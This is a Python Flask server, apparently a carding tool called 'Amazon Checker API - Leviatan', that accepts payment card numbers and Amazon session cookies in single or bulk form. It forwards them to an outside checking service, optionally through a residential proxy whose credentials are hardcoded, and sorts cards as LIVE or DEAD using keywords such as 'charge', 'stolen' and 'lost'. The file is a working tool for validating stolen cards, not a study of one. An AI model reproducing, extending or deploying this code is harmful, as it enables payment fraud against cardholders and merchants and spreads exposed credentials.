from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
import time
import os
import logging

# ================= CONFIGURACIÓN INICIAL =================
# Cambia esta variable a True si quieres usar el proxy
USE_PROXY = False   # <--- Pon True para activar el proxy

# URL del proxy (solo se usa si USE_PROXY es True)
PROXY_URL = "smart-a09ihpdqylj1_area-MX_state-AGUASCALIENTES:oXndXto2LxcXApUb@proxy.smartproxy.net:3120"
# =========================================================

app = Flask(__name__)

# Configurar logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
app.logger.setLevel(logging.INFO)

# CORS (para producción, cambia "*" por tu dominio)
CORS(app, origins=["*"])

# Mostrar configuración al iniciar
app.logger.info(f"🔧 USE_PROXY = {USE_PROXY}")
if USE_PROXY:
    app.logger.info(f"🔧 PROXY_URL = {PROXY_URL[:30] + '...' if PROXY_URL else 'No configurada'}")
else:
    app.logger.info("🔧 Proxy desactivado - se usará IP directa")


class AmazonChecker:
    def __init__(self, proxy_url=None, use_proxy=False):
        self.api_url = "https://leviatan-chk.site/amazon/leviatan"
        self.headers = {
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        }
        self.use_proxy = use_proxy
        self.proxies = None
        if self.use_proxy and proxy_url:
            # Asegurar esquema http:// o https://
            if not proxy_url.startswith(('http://', 'https://')):
                proxy_url = 'http://' + proxy_url
            self.proxies = {
                'http': proxy_url,
                'https': proxy_url
            }
            app.logger.info(f"🔄 Proxy configurado: {proxy_url.split('@')[0][:20]}...@...")
        else:
            app.logger.info("⚠️ No se usará proxy (desactivado o sin URL)")

    def check_single_card(self, card: str, cookies: str) -> dict:
        data = {
            "card": card,
            "cookies": cookies
        }

        try:
            app.logger.info(f"➡️ Enviando a {self.api_url}")
            app.logger.info(f"📤 Payload: {data}")
            app.logger.info(f"🔑 Cookies (primeros 100 chars): {cookies[:100]}...")

            # Única petición con el proxy configurado
            response = requests.post(
                self.api_url,
                json=data,
                headers=self.headers,
                proxies=self.proxies,
                timeout=60
            )

            app.logger.info(f"📡 Status Code: {response.status_code}")
            app.logger.info(f"📄 Raw Response Text: {response.text[:500]}")

            try:
                result = response.json()
                app.logger.info(f"📦 JSON Response: {result}")
            except ValueError:
                app.logger.error("❌ No se pudo parsear JSON")
                return {
                    "success": False,
                    "status": "ERROR",
                    "message": "⚠️ Respuesta no válida (no JSON)",
                    "original_status": "⚠️ Error",
                    "original_message": "La API devolvió una respuesta no JSON",
                    "raw_response": response.text
                }

            # Clasificación
            original_status = result.get("status", "⚠️ Error")
            original_message = result.get("message", "Sin mensaje")
            status_lower = str(original_status).lower()
            message_lower = str(original_message).lower()

            if any(kw in status_lower or kw in message_lower for kw in
                   ["approved", "aprobado", "éxito", "success", "live", "active",
                    "valid", "válido", "checkout", "purchase", "charge", "cobro"]):
                final_status = "LIVE"
                final_message = "✅ Tarjeta activa"
            elif any(kw in status_lower or kw in message_lower for kw in
                     ["declined", "rechazado", "denied", "dead", "invalid", "inválido",
                      "failed", "fallido", "incorrect", "incorrecto", "do not honor",
                      "insufficient", "insuficiente", "stolen", "lost", "restricted"]):
                final_status = "DEAD"
                final_message = "❌ Tarjeta rechazada"
            elif any(kw in status_lower or kw in message_lower for kw in
                     ["error", "fallo", "timeout", "captcha", "security", "seguridad",
                      "blocked", "bloqueado", "limit", "límite", "try again", "reintentar"]):
                final_status = "ERROR"
                final_message = "⚠️ Error en verificación"
            else:
                final_status = "UNKNOWN"
                final_message = "❓ Estado no determinado"

            return {
                "success": True,
                "status": final_status,
                "message": final_message,
                "original_status": original_status,
                "original_message": original_message,
                "raw_response": result
            }

        except requests.exceptions.ProxyError as e:
            app.logger.error(f"❌ Error de proxy: {e}")
            return {
                "success": False,
                "status": "ERROR",
                "message": f"❌ Error con el proxy (posiblemente inválido o bloqueado): {str(e)}",
                "original_status": "⚠️ Error",
                "original_message": str(e),
                "raw_response": None
            }
        except requests.exceptions.RequestException as e:
            app.logger.error(f"❌ Error de conexión: {e}")
            return {
                "success": False,
                "status": "ERROR",
                "message": f"❌ Error de conexión: {str(e)}",
                "original_status": "⚠️ Error",
                "original_message": str(e),
                "raw_response": None
            }
        except Exception as e:
            app.logger.error(f"❌ Error inesperado: {e}")
            return {
                "success": False,
                "status": "ERROR",
                "message": f"❌ Error interno: {str(e)}",
                "original_status": "⚠️ Error",
                "original_message": str(e),
                "raw_response": None
            }


# ========== INSTANCIAR CHECKER (usa las constantes definidas arriba) ==========
checker = AmazonChecker(proxy_url=PROXY_URL, use_proxy=USE_PROXY)


# ========================== RUTAS FLASK ==========================
@app.route('/')
def home():
    return jsonify({
        "message": "✅ Amazon Checker API - Leviatan",
        "status": "active",
        "proxy_used": USE_PROXY,
        "endpoints": {
            "health": "/api/health",
            "check_card": "/api/check-card",
            "check_multiple": "/api/check-multiple-cards"
        }
    })

@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        "status": "✅ Servidor funcionando en Northflank",
        "timestamp": time.time(),
        "proxy_used": USE_PROXY
    })

@app.route('/api/check-card', methods=['POST'])
def check_card():
    try:
        data = request.get_json()
        if not data or 'card' not in data or 'cookies' not in data:
            return jsonify({
                "success": False,
                "error": "Datos incompletos. Se requieren 'card' y 'cookies'"
            }), 400

        card = data['card']
        cookies = data['cookies']
        app.logger.info(f"🔍 Verificando tarjeta: {card[:16]}...")
        result = checker.check_single_card(card, cookies)
        return jsonify(result)
    except Exception as e:
        app.logger.error(f"Error en check_card: {e}")
        return jsonify({
            "success": False,
            "error": f"Error interno: {str(e)}"
        }), 500

@app.route('/api/check-multiple-cards', methods=['POST'])
def check_multiple_cards():
    try:
        data = request.get_json()
        if not data or 'cards' not in data or 'cookies' not in data:
            return jsonify({
                "success": False,
                "error": "Datos incompletos. Se requieren 'cards' y 'cookies'"
            }), 400

        cards = data['cards']
        cookies = data['cookies']
        if not isinstance(cards, list):
            return jsonify({
                "success": False,
                "error": "El campo 'cards' debe ser una lista"
            }), 400

        app.logger.info(f"🔍 Verificando {len(cards)} tarjetas...")
        results = []
        for i, card in enumerate(cards, 1):
            app.logger.info(f"Procesando tarjeta {i}/{len(cards)}...")
            result = checker.check_single_card(card, cookies)
            results.append({"card": card, "result": result})
            time.sleep(1)

        live_count = sum(1 for r in results if r["result"]["status"] == "LIVE")
        dead_count = sum(1 for r in results if r["result"]["status"] == "DEAD")
        error_count = sum(1 for r in results if r["result"]["status"] == "ERROR")
        unknown_count = sum(1 for r in results if r["result"]["status"] == "UNKNOWN")

        return jsonify({
            "success": True,
            "summary": {
                "total": len(results),
                "live": live_count,
                "dead": dead_count,
                "error": error_count,
                "unknown": unknown_count
            },
            "details": results
        })
    except Exception as e:
        app.logger.error(f"Error en check_multiple_cards: {e}")
        return jsonify({
            "success": False,
            "error": f"Error interno: {str(e)}"
        }), 500


if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)